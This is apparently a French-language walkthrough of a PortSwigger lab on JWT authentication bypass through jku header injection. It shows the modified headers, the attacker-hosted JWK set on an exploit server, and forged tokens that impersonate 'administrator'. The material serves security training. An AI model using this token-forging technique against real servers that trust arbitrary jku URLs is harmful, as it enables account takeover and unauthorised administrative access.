---
icon: id-card
---

# Bypass de l’authentification JWT par injection du paramètre jku

### JWT authentication bypass via jku header injection

{% embed url="https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-jku-header-injection" %}

**Contexte du laboratoire**

Ce laboratoire utilise un mécanisme de gestion de session basé sur JWT.\
Le serveur prend en charge le paramètre **jku** dans l’en-tête du JWT, qui indique l’URL depuis laquelle récupérer la clé publique (JWK) utilisée pour vérifier la signature.

La vulnérabilité provient du fait que le serveur **ne vérifie pas si l’URL fournie dans `jku` appartient à un domaine de confiance**. Il est donc possible de forcer le serveur à récupérer une clé publique contrôlée par l’attaquant.

Objectif :

* Forger un JWT permettant l’accès au panneau d’administration `/admin`
* Supprimer l’utilisateur **carlos**

Identifiants fournis :

* `wiener : peter`

**JWT initial**

Un JWT valide est récupéré après authentification avec l’utilisateur `wiener` :

{% code overflow="wrap" %}
```bash
eyJraWQiOiJhMjZmNDUwYy1lOWRjLTRlZTUtODRjOC1lYWQxNWNmNDE2NjkiLCJhbGciOiJSUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzU0ODI3OSwic3ViIjoid2llbmVyIn0.QdpQA5ISeH9BS1JttLfm9VCOWA28H6-RDgCV59L5KVr3B8qLBXtt6DgQ32eW6mlKldZ8ZWhufcaPEsReqERGdhvgAWrQhruF7awvsGceHFQgxxBqcW3Yd3urPIZzl-S_EdIVaUwxgLkOv9acYUG1h9GJqgSFIyAjB8JuxQSHSHItzJSTHVMNQ9ffYDOb3fOQW64_LQko2rWUZLRhkG1-JTX3xYA03FOlvbVC4BfXKCBWV-dlrQaeFV8JgrMr-uDKhnJuzD34xFfjav0SXPedTRwMLhnThyFJJzx5OZwSnTUEuqlnipndHvjOhxYX-0OVbqpONwRrd41buEK1EI_HqA
```
{% endcode %}

**Modification de l’en-tête JWT**

L’attaque consiste à ajouter le paramètre **jku** dans l’en-tête afin d’indiquer une URL publique hébergée sur l’Exploit Server, qui servira une clé JWK contrôlée.

En-tête modifié :

```json
{
    "kid": "a26f450c-e9dc-4ee5-84c8-ead15cf41669",
    "alg": "RS256",
    "jku": "https://exploit-0ae10050046bd52081d5b68301ca00be.exploit-server.net"
}
```

**Génération d’une paire de clés RSA**

Une nouvelle paire de clés RSA est générée côté attaquant.

<figure><img src="../../.gitbook/assets/image (135).png" alt=""><figcaption></figcaption></figure>

La clé publique est convertie au format JWK afin d’être servie par l’Exploit Server.

<figure><img src="../../.gitbook/assets/image (136).png" alt=""><figcaption></figcaption></figure>

Contenu du JWK public :

```json
{
    "kty": "RSA",
    "e": "AQAB",
    "kid": "0d619b98-b4a6-4252-9d3e-f3705433634b",
    "n": "0FSyZZCfIph7feIKpr08HrjTGt-X4N1V8LcH_Sr9hHGPuOfHleZ381WuI6AgBee2VFNtJkUJ9QUJnh3I-CcQmuvFH4HqbJ2bqw0ywVHXDnPyctPYCDQyIkBC13Foe_R7z0nmR1eByk4DM0DFJX2YqO96Q6ND8ZmjtbI6ODvzl6ZCN6pmFK9tGwGzlGeNxauIliRH3vrdvtp1_Klz104RzYfxltzPC21EIQIpdWFoTpwzW7TFZBTiL-_6OYbP1X-GxpiQ2V-TTpOGfRcu3upetF1EE3rJvz4mh65EXIIQVCRIAafIwlVGiwTjL55vCXvc6JggG4Nf6nJgcD9PaY6p0Q"
}
```

**Hébergement du JWK sur l’Exploit Server**

Le JWK est exposé sous la forme d’un ensemble de clés, comme attendu par le serveur cible :

```json
{
   "keys": [
{
    "kty": "RSA",
    "e": "AQAB",
    "kid": "0d619b98-b4a6-4252-9d3e-f3705433634b",
    "n": "0FSyZZCfIph7feIKpr08HrjTGt-X4N1V8LcH_Sr9hHGPuOfHleZ381WuI6AgBee2VFNtJkUJ9QUJnh3I-CcQmuvFH4HqbJ2bqw0ywVHXDnPyctPYCDQyIkBC13Foe_R7z0nmR1eByk4DM0DFJX2YqO96Q6ND8ZmjtbI6ODvzl6ZCN6pmFK9tGwGzlGeNxauIliRH3vrdvtp1_Klz104RzYfxltzPC21EIQIpdWFoTpwzW7TFZBTiL-_6OYbP1X-GxpiQ2V-TTpOGfRcu3upetF1EE3rJvz4mh65EXIIQVCRIAafIwlVGiwTjL55vCXvc6JggG4Nf6nJgcD9PaY6p0Q"
}
   ]
}
```

<figure><img src="../../.gitbook/assets/image (137).png" alt=""><figcaption></figcaption></figure>

**En-tête final du JWT**

Le champ **kid** est mis à jour pour correspondre à celui du JWK hébergé, et le **jku** pointe vers l’URL exacte du fichier exposé :

```json
{
    "kid": "0d619b98-b4a6-4252-9d3e-f3705433634b",
    "alg": "RS256",
    "jku": "https://exploit-0ae10050046bd52081d5b68301ca00be.exploit-server.net/exploit"
}
```

<figure><img src="../../.gitbook/assets/image (140).png" alt=""><figcaption></figcaption></figure>

**Signature et élévation de privilèges**

Le JWT est signé avec la **clé privée** correspondant à la clé publique exposée.

<figure><img src="../../.gitbook/assets/image (139).png" alt="" width="563"><figcaption></figcaption></figure>

La charge utile est modifiée pour usurper un utilisateur administrateur :

```json
{
  "iss": "portswigger",
  "exp": 1767548841,
  "sub": "administrator"
}
```

JWT final :

```bash
eyJraWQiOiIwZDYxOWI5OC1iNGE2LTQyNTItOWQzZS1mMzcwNTQzMzYzNGIiLCJhbGciOiJSUzI1NiIsImprdSI6Imh0dHBzOi8vZXhwbG9pdC0wYWUxMDA1MDA0NmJkNTIwODFkNWI2ODMwMWNhMDBiZS5leHBsb2l0LXNlcnZlci5uZXQvZXhwbG9pdCJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsImV4cCI6MTc2NzU0ODg0MSwic3ViIjoiYWRtaW5pc3RyYXRvciJ9.QWCX9x4q3baQllVGwrVewi5-lPXFEvLltEn9hm3mwSz4XjDbBXABtUL5bB5bUL4_kE1tQrbgG5JFwsHocV6pew8hvm3mZ-0yspsr7bc-qD7RYBU8jecC2wX2R8TflGtKgIKf9KwWPLxRDWkYPOBIbwhSp5HTAbe9Ns4ZZVUz7_nIcypKHyJBOSXSCLHQI7HUrkll3ekHiR9a-n7gSeVkJ3-qnrMBDibasazlChaoxVaLRQGsFrEX7xFKA1eYYM1SxnhfHSO6Q-txUmdOtzAMEdlsSAOPIyJ5aRvIkSDBwHNzl8ouEl5c-qEjmEfShgUuNY6HIERn96HRIj5xGQgIGg
```

<figure><img src="../../.gitbook/assets/image (141).png" alt=""><figcaption></figcaption></figure>
